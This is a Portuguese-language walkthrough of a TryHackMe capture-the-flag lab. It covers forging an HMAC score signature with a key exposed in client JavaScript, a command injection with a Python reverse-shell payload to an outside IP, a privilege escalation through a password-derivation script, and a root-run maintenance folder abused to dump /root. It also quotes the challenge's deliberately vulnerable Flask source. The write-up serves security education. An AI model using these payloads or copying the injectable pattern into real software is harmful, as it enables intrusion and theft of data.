<img width="1279" height="994" alt="image" src="https://github.com/user-attachments/assets/b798eda9-34f3-40ba-b55d-39a204b0a2b8" /># SQ1: The Unwinnable Game

>  **TryHackME CTF Writeup** — Exploração de uma aplicação web vulnerável a falsificação de assinatura HMAC (segredo exposto no client-side) e injeção de comando (Command Injection), seguida de escalação de privilégios via script de automação com permissões de root.
> 

<img width="1279" height="994" alt="image" src="https://github.com/user-attachments/assets/4c70621e-5dd1-4298-98c8-bd5b436beed0" />


<img width="935" height="543" alt="image" src="https://github.com/user-attachments/assets/d28634f5-ac1b-441d-95da-0252d0584c9e" />


##  Sumário

- **Reconhecimento:** Nmap para descobrir o serviço web
- **Fase 1:** Engenharia reversa do jogo e falsificação da assinatura HMAC-SHA256
- **Fase 2:** Command Injection no endpoint `/api/recover` → shell reverso
- **Fase 3:** Escalação para o usuário `operator` via script de rotação de senha determinístico
- **Fase 4:** Escalação para `root` abusando de uma automação de manutenção
- **Flags capturadas:** 3

---

##  Reconhecimento

O IP alvo não abria nada no navegador na porta padrão, então rodei um **Nmap** para enumerar os serviços disponíveis.

<img width="1171" height="409" alt="image" src="https://github.com/user-attachments/assets/e88d47d5-f327-4ccc-a86d-c6065170a529" />


O serviço web estava escondido na porta **31337**:

<img width="870" height="765" alt="image" src="https://github.com/user-attachments/assets/14a17a97-90f2-4168-9102-f612b0e6d5cb" />


Ao acessar, encontrei um mini-game: um "pega-toupeira" com o Yeti, onde é preciso clicar nele antes que desapareça. O tempo de reação diminui a cada rodada, tornando o jogo **matematicamente impossível** de vencer legitimamente — um sinal claro de que a vulnerabilidade estava na lógica de validação do servidor, não na habilidade do jogador.

---

##  Fase 1 — Quebrando o jogo (falsificação de HMAC)

Analisando o JavaScript do jogo, o client calcula uma assinatura HMAC-SHA256 do placar final antes de enviá-lo ao servidor:

```jsx

let score = 0;
let round = 0;
let currentCell = null;
let timeoutHandle = null;
let gameActive = false;

function cells() {
  return document.querySelectorAll(".cell");
}

function startGame() {
  score = 0;
  round = 0;
  gameActive = true;
  document.getElementById("score").textContent = score;
  document.getElementById("game-over").classList.add("hidden");
  document.getElementById("result-message").textContent = "";
  nextRound();
}

function nextRound() {
  if (!gameActive) return;
  round++;
  const windowMs = Math.max(1000 * Math.pow(0.75, round - 1), 10);
  cells().forEach((c) => c.classList.remove("active"));
  const list = cells();
  const idx = Math.floor(Math.random() * list.length);
  currentCell = list[idx];
  currentCell.classList.add("active");
  currentCell.innerHTML = '<img src="/static/img/bandit-yeti.png" alt="Bandit Yeti" class="yeti-sprite">';
  clearTimeout(timeoutHandle);
  timeoutHandle = setTimeout(endGame, windowMs);
}

function hitCell(cell) {
  if (!gameActive || cell !== currentCell) return;
  clearTimeout(timeoutHandle);
  score++;
  document.getElementById("score").textContent = score;
  cell.classList.remove("active");
  cell.textContent = "";
  nextRound();
}

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  const resultEl = document.getElementById("result-message");
  if (data.won) {
    resultEl.textContent = data.message + " Redirecting to the vault...";
    setTimeout(() => {
      window.location.href = "/vault";
    }, 1200);
  } else if (data.ok) {
    resultEl.textContent = "Not this time. Nobody beats the Yeti's game.";
  } else {
    resultEl.textContent = "Error: " + data.error;
  }
}

async function endGame() {
  gameActive = false;
  if (currentCell) {
    currentCell.classList.remove("active");
    currentCell.textContent = "";
  }
  document.getElementById("final-score").textContent = score;
  document.getElementById("game-over").classList.remove("hidden");
  await submitScore(score);
}

document.addEventListener("DOMContentLoaded", () => {
  cells().forEach((c) => c.addEventListener("click", () => hitCell(c)));
  document.getElementById("start-btn").addEventListener("click", startGame);
  document.getElementById("retry-btn").addEventListener("click", startGame);
});
```

O ponto-chave: a constante `SCORE_SECRET` — a chave usada para assinar o HMAC — está **hardcoded no próprio client**. Isso quebra completamente a garantia de integridade: qualquer pessoa pode assinar qualquer placar que quiser, inclusive um que nunca foi realmente jogado.

A implementação de HMAC-SHA256 usada pelo jogo (puro JS, sem libs externas):

```jsx
const SHA256_K = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
  0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
  0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
  0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
  0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
  0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
  0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
  0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
  0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
  0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
  0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]);

function rotr(x, n) {
  return (x >>> n) | (x << (32 - n));
}

function sha256(message) {
  const H = new Uint32Array([
    0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c,
    0x1f83d9ab, 0x5be0cd19,
  ]);

  const len = message.length;
  const bitLen = len * 8;
  const mod = (len + 9) % 64;
  const padLen = mod === 0 ? 0 : 64 - mod;
  const total = len + 9 + padLen;
  const buf = new Uint8Array(total);
  buf.set(message, 0);
  buf[len] = 0x80;

  const dv = new DataView(buf.buffer);
  const hi = Math.floor(bitLen / 0x100000000);
  const lo = bitLen >>> 0;
  dv.setUint32(total - 8, hi, false);
  dv.setUint32(total - 4, lo, false);

  const w = new Uint32Array(64);
  for (let offset = 0; offset < total; offset += 64) {
    for (let i = 0; i < 16; i++) {
      w[i] = dv.getUint32(offset + i * 4, false);
    }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
      const s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0;
    }

    let a = H[0], b = H[1], c = H[2], d = H[3];
    let e = H[4], f = H[5], g = H[6], h = H[7];

    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
      const ch = (e & f) ^ (~e & g);
      const temp1 = (h + S1 + ch + SHA256_K[i] + w[i]) >>> 0;
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const temp2 = (S0 + maj) >>> 0;

      h = g; g = f; f = e; e = (d + temp1) >>> 0;
      d = c; c = b; b = a; a = (temp1 + temp2) >>> 0;
    }

    H[0] = (H[0] + a) >>> 0;
    H[1] = (H[1] + b) >>> 0;
    H[2] = (H[2] + c) >>> 0;
    H[3] = (H[3] + d) >>> 0;
    H[4] = (H[4] + e) >>> 0;
    H[5] = (H[5] + f) >>> 0;
    H[6] = (H[6] + g) >>> 0;
    H[7] = (H[7] + h) >>> 0;
  }

  const out = new Uint8Array(32);
  const odv = new DataView(out.buffer);
  for (let i = 0; i < 8; i++) odv.setUint32(i * 4, H[i], false);
  return out;
}

function concatBytes(a, b) {
  const out = new Uint8Array(a.length + b.length);
  out.set(a, 0);
  out.set(b, a.length);
  return out;
}

function hmacSha256(keyBytes, message) {
  const blockSize = 64;
  let key = keyBytes;
  if (key.length > blockSize) key = sha256(key);
  if (key.length < blockSize) {
    const padded = new Uint8Array(blockSize);
    padded.set(key);
    key = padded;
  }
  const oKeyPad = new Uint8Array(blockSize);
  const iKeyPad = new Uint8Array(blockSize);
  for (let i = 0; i < blockSize; i++) {
    oKeyPad[i] = key[i] ^ 0x5c;
    iKeyPad[i] = key[i] ^ 0x36;
  }
  const inner = sha256(concatBytes(iKeyPad, message));
  return sha256(concatBytes(oKeyPad, inner));
}

function bytesToHex(bytes) {
  return Array.from(bytes)
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("");
}

function hmacSha256Hex(keyStr, msgStr) {
  const enc = new TextEncoder();
  const digest = hmacSha256(enc.encode(keyStr), enc.encode(msgStr));
  return bytesToHex(digest);
}
```

### Interceptando a requisição

Usando o Burp Suite para interceptar o tráfego, confirmei que o client envia um `POST /api/score` com o placar e a assinatura:

<img width="965" height="749" alt="image" src="https://github.com/user-attachments/assets/7b267285-28b0-4323-869c-a47debad8f1b" />


A assinatura original era `b8623f8cdfc99d3cae8b46c38eda8a415ae6b9878996e91718970a66eaa2d39d` — a ideia agora era forjar uma nova assinatura para um `score` qualquer e virar `won: true`.

**Resumo da vulnerabilidade:** o algoritmo é HMAC-SHA256, e a chave secreta usada no servidor é exatamente a mesma exposta no JS do client:

```
SCORE_SECRET = "yeti-loves-round-numbers"
```

### Forjando a assinatura

Usei o próprio código `hmacSha256Hex` direto no console do navegador, passando a chave e um score arbitrário (`100`, bem acima do necessário para vencer):

<img width="1274" height="916" alt="image" src="https://github.com/user-attachments/assets/5fd2c034-54ad-4205-898b-17918984d02e" />


```
hmacSha256Hex("yeti-loves-round-numbers", "100")
→ ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc
```

Enviei o par `score=100` / `sig=ec84...` pelo Repeater do Burp Suite:

<img width="1067" height="544" alt="image" src="https://github.com/user-attachments/assets/8185fa58-081d-4dbb-8873-5656edf7301d" />


O servidor respondeu `won: true`. 

Para seguir a experiência pelo navegador (e ser redirecionado para `/vault` normalmente), ativei a interceptação no Burp e troquei o `score`/`sig` da requisição em tempo real, antes de ela seguir para o servidor:

[Gravação de tela de 2026-12-28 20-05-45 (online-video-cutter.com)(1).mp4](SQ1%20The%20Unwinnable%20Game/Gravao_de_tela_de_2026-12-28_20-05-45_(online-video-cutter.com)(1).mp4)

<img width="1114" height="709" alt="image" src="https://github.com/user-attachments/assets/e6f2c7e1-87a6-43f6-ad09-f53adc7d195e" />


---

##  Fase 2 — Command Injection no `/vault`

Dentro do `/vault`, havia um formulário de "recuperação de cofre por household" (`household`), que enviava o valor para `/api/recover`:

```jsx
document.getElementById("recover-form").addEventListener("submit", async (e) => {
  e.preventDefault();
  const household = document.getElementById("household").value;
  const res = await fetch("/api/recover", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: "household=" + encodeURIComponent(household),
  });
  const data = await res.json();
  document.getElementById("recover-output").textContent = data.output || data.error || "";
});
```

Testando o campo `household` com metacaracteres de shell, ficou evidente que o valor era injetado direto em um comando no servidor:

<img width="1274" height="505" alt="image" src="https://github.com/user-attachments/assets/2aa18cfb-df04-4460-ac50-e2c23e8912c8" />


Como a stack era Python/Flask, tentei obter um shell reverso diretamente pelo payload:

```
;python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.143.16",9001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'
```

<img width="538" height="426" alt="image" src="https://github.com/user-attachments/assets/20e6aafe-ea7f-4f11-80c3-82a9d20ffd02" />


E recebi a conexão no listener local:



### Confirmando a causa raiz no código-fonte

Com acesso ao shell, li o `app.py` da aplicação, que confirma as duas vulnerabilidades exploradas:

```python
import hmac
import hashlib
import os
import subprocess

from flask import Flask, request, jsonify, render_template, session, redirect, url_for

app = Flask(__name__)
app.secret_key = os.urandom(32)

# Deliberately exposed to the client too (see static/game.js). This is the
# challenge's core lesson, not an oversight. A signature only proves
# possession of the key, and this key ships in the bundle.
SCORE_SECRET = "yeti-loves-round-numbers"
WIN_SCORE = 50

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/api/score", methods=["POST"])
def api_score():
    data = request.get_json(force=True, silent=True) or {}
    score = data.get("score")
    sig = data.get("sig")
    if not isinstance(score, int) or not isinstance(sig, str):
        return jsonify({"ok": False, "error": "malformed request"}), 400

    expected = hmac.new(
        SCORE_SECRET.encode(), str(score).encode(), hashlib.sha256
    ).hexdigest()
    if not hmac.compare_digest(expected, sig):
        return jsonify({"ok": False, "error": "signature invalid"}), 403

    if score >= WIN_SCORE:
        session["won"] = True
        return jsonify(
            {
                "ok": True,
                "won": True,
                "message": "That's... not supposed to happen.",
            }
        )
    return jsonify({"ok": True, "won": False})

@app.route("/vault")
def vault():
    if not session.get("won"):
        return redirect(url_for("index"))
    return render_template("vault.html")

@app.route("/api/recover", methods=["POST"])
def api_recover():
    if not session.get("won"):
        return jsonify({"error": "not authorized"}), 403
    household = request.form.get("household", "")
    # Pull the household's bundle back out of the stream and restore it.
    # Deliberately vulnerable: the household name is concatenated straight
    # into the shell command that drives the recovery helper.
    cmd = "/opt/cypher-stream/recover.sh " + household
    try:
        out = subprocess.check_output(
            cmd, shell=True, stderr=subprocess.STDOUT, timeout=10
        ).decode(errors="replace")
    except Exception as exc:  # noqa: BLE001 - intentionally broad for a debug tool
        out = str(exc)
    return jsonify({"output": out})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=31337, threaded=True)
```

O comentário do próprio código confirma: o parâmetro `household` é concatenado diretamente em uma chamada `subprocess.check_output(..., shell=True)`, sem nenhuma sanitização — uma Command Injection clássica.

Já no sistema, encontrei a primeira flag na home do usuário `relay`:

<img width="449" height="223" alt="image" src="https://github.com/user-attachments/assets/ebd658a6-3ad8-4f22-b050-386af191672a" />


---

## 🔑 Fase 3 — Escalação para o usuário `operator`

Olhando o histórico do bash do usuário `relay`, dois arquivos chamaram atenção: `flag_enun` e `keygen.py`.

<img width="667" height="736" alt="image" src="https://github.com/user-attachments/assets/2fdc7552-8070-4137-b093-60ac9a46a7a7" />


<img width="790" height="227" alt="image" src="https://github.com/user-attachments/assets/e2a8d5de-6ce9-4e4c-981f-7ff769311b36" />


> 🚩 **Flag #2 encontrada**
> 

<img width="908" height="234" alt="image" src="https://github.com/user-attachments/assets/f8e3828b-ad39-42d5-935c-a45ba942cfef" />


### Analisando o `keygen.py`

```python
#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]

if __name__ == "__main__":
    print(operator_password())
```

> *Tradução do comentário do código:*
Relé Cypher Stream. Utilitário de rotação de chaves de operador. Ferramenta interna. Regenera a senha da conta de manutenção do operador sempre que a imagem do relé é reinstalada, garantindo que a mesma senha nunca seja utilizada em implantações diferentes. O valor é derivado do nome de host (hostname) da própria máquina, combinado com um parâmetro fixo de rotação (salt). É um processo determinístico: não há estado a ser preservado nem segredos expostos em arquivos de configuração. Não publique o parâmetro de rotação (salt) em nenhum local acessível ao público. (B.)
> 

A "senha determinística" é, na prática, uma falsa segurança: como o script e o salt estão acessíveis a qualquer usuário que comprometa a máquina, basta **executar o próprio script** para gerar a senha válida do `operator`.

```python
relay@tryhackme-2404:/opt/cypher-stream$ python3 keygen.py
88986b5ea2e6d9c5
```

<img width="635" height="150" alt="image" src="https://github.com/user-attachments/assets/c443a55f-aa46-4f44-98de-429b55826c91" />


Com a senha gerada, usei `su operator` para trocar de usuário e capturar a terceira flag:

<img width="546" height="115" alt="image" src="https://github.com/user-attachments/assets/ea33f348-7762-4044-87ee-0d3018b9749c" />


---

##  Fase 4 — Escalação para `root`

Com o shell como `operator`, verifiquei usuários do sistema e binários SUID:

```python
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
...
relay:x:1001:1001::/home/relay:/bin/bash
operator:x:1002:37::/home/operator:/bin/bash
```

```
find / -perm -4000 2>/dev/null
```

Nenhum binário SUID incomum — nada de óbvio por aí. Mas um `README` na home do `operator` dava a pista real:

> Operator,
You don't get sudo. You know why. Whatever needs doing that requires root, a restart, a cleanup, a config reload, drop it in `maintenance/` and it gets picked up and actioned within a few seconds.
Don't make me regret this.
> 
> 
> *Tradução:* Operador, você não tem acesso ao `sudo`. Você sabe o porquê. Qualquer tarefa que exija privilégios de root — reinicialização, limpeza, recarga de configuração — basta colocá-la no diretório `maintenance/`; ela será detectada e executada em poucos segundos. Não me faça me arrepender disso.
> 

Ou seja: existe um processo rodando como **root** que varre a pasta `maintenance/` e executa qualquer script colocado ali. Isso é uma escalação de privilégios direta.

Antes disso, melhorei o shell usando o Metasploit (handler + `multi/handler`) para ganhar mais estabilidade e facilitar a próxima etapa:

<img width="860" height="596" alt="image" src="https://github.com/user-attachments/assets/5b3e99c9-db61-4da1-9139-7ca48b976b61" />


<img width="925" height="825" alt="image" src="https://github.com/user-attachments/assets/6426a65e-e08a-4239-b604-c772d77a9e2b" />


### Script de exfiltração

Criei um script que percorre `/root`, lê todo arquivo de texto encontrado e exporta o conteúdo para um arquivo acessível ao `operator`:

```bash
cat << 'EOF' > /home/operator/maintenance/leitor.sh
#!/bin/bash

PASTA="${1:-/root}"
SAIDA="${2:-/home/operator/resultado.txt}"

if [ ! -d "$PASTA" ]; then
    echo "Erro: '$PASTA' nao e um diretorio valido."
    exit 1
fi

: > "$SAIDA"

find "$PASTA" -type f 2>/dev/null | sort | while IFS= read -r arquivo; do
    {
        echo "=========================================="
        echo "ARQUIVO: $arquivo"
        echo "=========================================="
        if file "$arquivo" | grep -qiE 'text|json|xml|empty|ascii|utf-8'; then
            cat "$arquivo" 2>&1
            echo ""
        else
            echo "[Arquivo binario ou nao-texto - ignorado]"
        fi
    } >> "$SAIDA"
done

echo "Concluido! Exportado para: $SAIDA"
EOF
```

Movi o script para `/home/operator/maintenance/`, e o processo de automação (rodando como root) o executou automaticamente em poucos segundos, varrendo `/root` e gravando o resultado em `/home/operator/resultado.txt`.

Nesse arquivo estava a flag final:

>  **`THM{the_yeti_trusted_too_soon}`**
> 

---

##  Resumo das flags

| # | Flag | Contexto |
| --- | --- | --- |
| 1 | *(ver screenshot)* | Home do usuário `relay`, obtida via Command Injection |
| 2 | *(ver screenshot)* | Home do usuário `relay`, após análise do histórico bash |
| 3 | `THM{the_yeti_trusted_too_soon}` | Root, via exfiltração usando a automação de `maintenance/` |

##  Lições aprendidas

- **Nunca confie em validações feitas no client.** Um HMAC só prova posse da chave — se a chave vaza no bundle JS, qualquer um pode forjar assinaturas válidas.
- **Nunca concatene input do usuário em comandos de shell.** `subprocess.check_output(cmd, shell=True)` com strings não sanitizadas é a receita clássica para Command Injection.
- **"Sem sudo" não é sinônimo de "sem escalação".** Qualquer automação que rode como root e aceite artefatos de um usuário sem privilégios (como uma pasta `maintenance/` monitorada) é, na prática, uma porta para virar root.
- **Segredos "determinísticos" derivados de valores previsíveis (hostname + salt fixo) não são segredos** — se o algoritmo e o salt são recuperáveis, a senha também é.
